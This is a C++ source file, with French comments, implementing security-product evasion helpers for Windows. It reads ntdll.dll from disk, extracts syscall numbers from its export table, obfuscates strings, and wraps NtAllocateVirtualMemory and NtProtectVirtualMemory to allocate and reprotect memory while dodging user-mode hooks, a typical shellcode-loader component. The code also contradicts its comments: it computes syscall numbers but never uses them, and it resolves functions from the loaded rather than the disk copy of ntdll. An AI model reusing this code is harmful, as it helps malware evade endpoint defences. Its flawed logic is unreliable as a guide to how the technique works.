#include "syscall.hpp"
#include "xstr.hpp"
#include <cstdint>
#include <fstream>
#include <windows.h>

namespace sc {

static std::vector<uint8_t> g_ntdll_disk;

static const std::vector<uint8_t>& get_ntdll() {
    if (g_ntdll_disk.empty()) {
        std::string path = XS("C:\\Windows\\System32\\ntdll.dll");
        std::ifstream f(path, std::ios::binary);
        g_ntdll_disk.assign(std::istreambuf_iterator<char>(f), {});
    }
    return g_ntdll_disk;
}

DWORD get_ssn(const char* func_name) {
    auto& ntdll = get_ntdll();
    if (ntdll.empty()) return 0xFFFFFFFF;
    auto* dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(ntdll.data());
    auto* nt  = reinterpret_cast<const IMAGE_NT_HEADERS*>(
        ntdll.data() + dos->e_lfanew);
    auto& exp_dir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    auto* exp = reinterpret_cast<const IMAGE_EXPORT_DIRECTORY*>(
        ntdll.data() + exp_dir.VirtualAddress);
    auto* names    = reinterpret_cast<const DWORD*>(ntdll.data() + exp->AddressOfNames);
    auto* ordinals = reinterpret_cast<const WORD*> (ntdll.data() + exp->AddressOfNameOrdinals);
    auto* funcs    = reinterpret_cast<const DWORD*>(ntdll.data() + exp->AddressOfFunctions);
    for (DWORD i = 0; i < exp->NumberOfNames; i++) {
        const char* name = reinterpret_cast<const char*>(ntdll.data() + names[i]);
        if (strcmp(name, func_name) != 0) continue;
        const uint8_t* fn = ntdll.data() + funcs[ordinals[i]];
        if (fn[0]==0x4C && fn[1]==0x8B && fn[2]==0xD1 && fn[3]==0xB8)
            return *reinterpret_cast<const DWORD*>(fn + 4);
        return 0xFFFFFFFF;
    }
    return 0xFFFFFFFF;
}

// Syscall via ntdll non-hookée lue depuis le disque
// On résout NtAllocateVirtualMemory/NtProtectVirtualMemory
// depuis la copie disque propre, puis on appelle via pointeur
static LPVOID resolve_clean(const char* name) {
    static HMODULE ntdll = LoadLibraryA(XS("ntdll.dll").c_str());
    return reinterpret_cast<LPVOID>(GetProcAddress(ntdll, name));
}

LPVOID alloc(SIZE_T size, ULONG protect) {
    static DWORD ssn = get_ssn("NtAllocateVirtualMemory");
    if (ssn == 0xFFFFFFFF)
        return VirtualAlloc(nullptr, size, MEM_COMMIT | MEM_RESERVE, protect);

    using NtAlloc_t = NTSTATUS(NTAPI*)(HANDLE,PVOID*,ULONG_PTR,PSIZE_T,ULONG,ULONG);
    auto fn = reinterpret_cast<NtAlloc_t>(resolve_clean("NtAllocateVirtualMemory"));
    if (!fn) return VirtualAlloc(nullptr, size, MEM_COMMIT | MEM_RESERVE, protect);

    PVOID base = nullptr; SIZE_T sz = size;
    NTSTATUS st = fn(GetCurrentProcess(), &base, 0, &sz,
                     MEM_COMMIT | MEM_RESERVE, protect);
    return (st == 0) ? base : nullptr;
}

bool protect(LPVOID addr, SIZE_T size, ULONG new_prot, PULONG old_prot) {
    static DWORD ssn = get_ssn("NtProtectVirtualMemory");
    if (ssn == 0xFFFFFFFF)
        return VirtualProtect(addr, size, new_prot,
                              reinterpret_cast<PDWORD>(old_prot)) != 0;

    using NtProt_t = NTSTATUS(NTAPI*)(HANDLE,PVOID*,PSIZE_T,ULONG,PULONG);
    auto fn = reinterpret_cast<NtProt_t>(resolve_clean("NtProtectVirtualMemory"));
    if (!fn) return VirtualProtect(addr, size, new_prot,
                                   reinterpret_cast<PDWORD>(old_prot)) != 0;

    PVOID base = addr; SIZE_T sz = size;
    NTSTATUS st = fn(GetCurrentProcess(), &base, &sz, new_prot, old_prot);
    return st == 0;
}

} // namespace sc